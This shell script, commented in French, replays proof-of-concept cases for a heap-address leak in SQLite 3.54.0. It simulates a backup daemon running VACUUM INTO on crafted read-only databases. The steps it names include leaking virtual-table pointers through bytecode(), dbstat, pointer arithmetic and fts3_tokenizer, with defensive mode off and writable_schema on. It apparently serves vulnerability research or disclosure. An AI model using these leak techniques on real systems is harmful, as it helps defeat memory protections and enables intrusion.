#!/bin/sh
# Rejoue les PoC de agents/heap-leak/ sur Linux x86_64 (SQLite 3.54.0, options Apple-like).
# Prerequis (binaires non fournis) :
#   SQLITE354  CLI sqlite3 3.54.0 compile avec les options Apple (ENABLE_FTS3/4/5,
#              ENABLE_FTS3_TOKENIZER, ENABLE_BYTECODE_VTAB, SYSTEM_MALLOC, DQS=3, ...)
#   SIM        harnais src/probe/vacuum_probe.c + sqlite3.c 3.54.0 (mode run =
#              sqlite3_open_v2(READONLY) + VACUUM main INTO, comme backupd/BackupAgent2)
#   SIM_NOF    (optionnel) meme harnais avec sqlite3_db_config(db,
#              SQLITE_DBCONFIG_ENABLE_FTS3_TOKENIZER, 0) si NOFTS3TOK=1 (comme BackupAgent2)
# Usage : SQLITE354=... SIM=... SIM_NOF=... sh run_local.sh
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
: "${SQLITE354:=sqlite3_354}"
: "${SIM:=sim}"
: "${SIM_NOF:=$SIM}"
TMP=${TMPDIR:-/tmp}/heap-leak-pocs
mkdir -p "$TMP"

build() { # build <db> <sql>
  rm -f "$1"
  "$SQLITE354" "$1" < "$2" >/dev/null 2>&1
}
show_pwn() { # show_pwn <db>
  printf '.dbconfig defensive off\nPRAGMA writable_schema=ON;\nSELECT rowid, quote(v) FROM pwn;\n' \
    | "$SQLITE354" "$1" 2>&1 | grep -v 'defensive'
}

echo "== 1. bytecode() : p4 'vtab:%p' en SQL (CLI, en memoire) =="
"$SQLITE354" :memory: "CREATE VIRTUAL TABLE ft USING fts5(a); INSERT INTO ft VALUES('hello'); SELECT addr,opcode,p4 FROM bytecode('SELECT * FROM ft') WHERE p4 LIKE 'vtab:%';"
"$SQLITE354" :memory: "CREATE VIRTUAL TABLE rt USING rtree(id,x1,x2); SELECT 'rt', p4 FROM bytecode('SELECT * FROM rt') WHERE p4 LIKE 'vtab:%'; SELECT 'dbstat', p4 FROM bytecode('SELECT * FROM dbstat') WHERE p4 LIKE 'vtab:%';"

echo "== 2. fuite via VACUUM (connexion READONLY neuve) : FTS5 -> hex du Fts5Table* =="
build "$TMP/vtab.db" "$HERE/leak_vtab_build.sql"
"$SIM" run "$TMP/vtab.db" "$TMP/vtab_out.db"; show_pwn "$TMP/vtab_out.db"
"$SIM" run "$TMP/vtab.db" "$TMP/vtab_out2.db" >/dev/null; show_pwn "$TMP/vtab_out2.db"

echo "== 3. variante sans table FTS (dbstat) : valeur brute vtab:... =="
build "$TMP/dbstat.db" "$HERE/leak_vtab_dbstat_build.sql"
"$SIM" run "$TMP/dbstat.db" "$TMP/dbstat_out.db"; show_pwn "$TMP/dbstat_out.db"

echo "== 4. variante arithmetique (+0x40) en SQL dans la meme requete =="
build "$TMP/arith.db" "$HERE/leak_vtab_arith_build.sql"
"$SIM" run "$TMP/arith.db" "$TMP/arith_out.db"; show_pwn "$TMP/arith_out.db"

echo "== 5. controle fts3_tokenizer : flag ON (defaut) =="
build "$TMP/tok_on.db" "$HERE/fts3tok_1arg_build.sql"
"$SIM" run "$TMP/tok_on.db" "$TMP/tok_on_out.db"; show_pwn "$TMP/tok_on_out.db"

echo "== 6. controle fts3_tokenizer : flag OFF (comme BackupAgent2, Test C1) =="
build "$TMP/tok_off.db" "$HERE/fts3tok_1arg_build.sql"
NOFTS3TOK=1 "$SIM_NOF" run "$TMP/tok_off.db" "$TMP/tok_off_out.db"; show_pwn "$TMP/tok_off_out.db"
echo "-- forme 2 arguments, flag OFF :"
build "$TMP/tok2.db" "$HERE/fts3tok_2arg_build.sql"
NOFTS3TOK=1 "$SIM_NOF" run "$TMP/tok2.db" "$TMP/tok2_out.db"; show_pwn "$TMP/tok2_out.db"
echo "-- argument lie (?) a la 1re forme, flag OFF :"
build "$TMP/tok3.db" "$HERE/fts3tok_bound_build.sql"
NOFTS3TOK=1 "$SIM_NOF" run "$TMP/tok3.db" "$TMP/tok3_out.db"; show_pwn "$TMP/tok3_out.db"
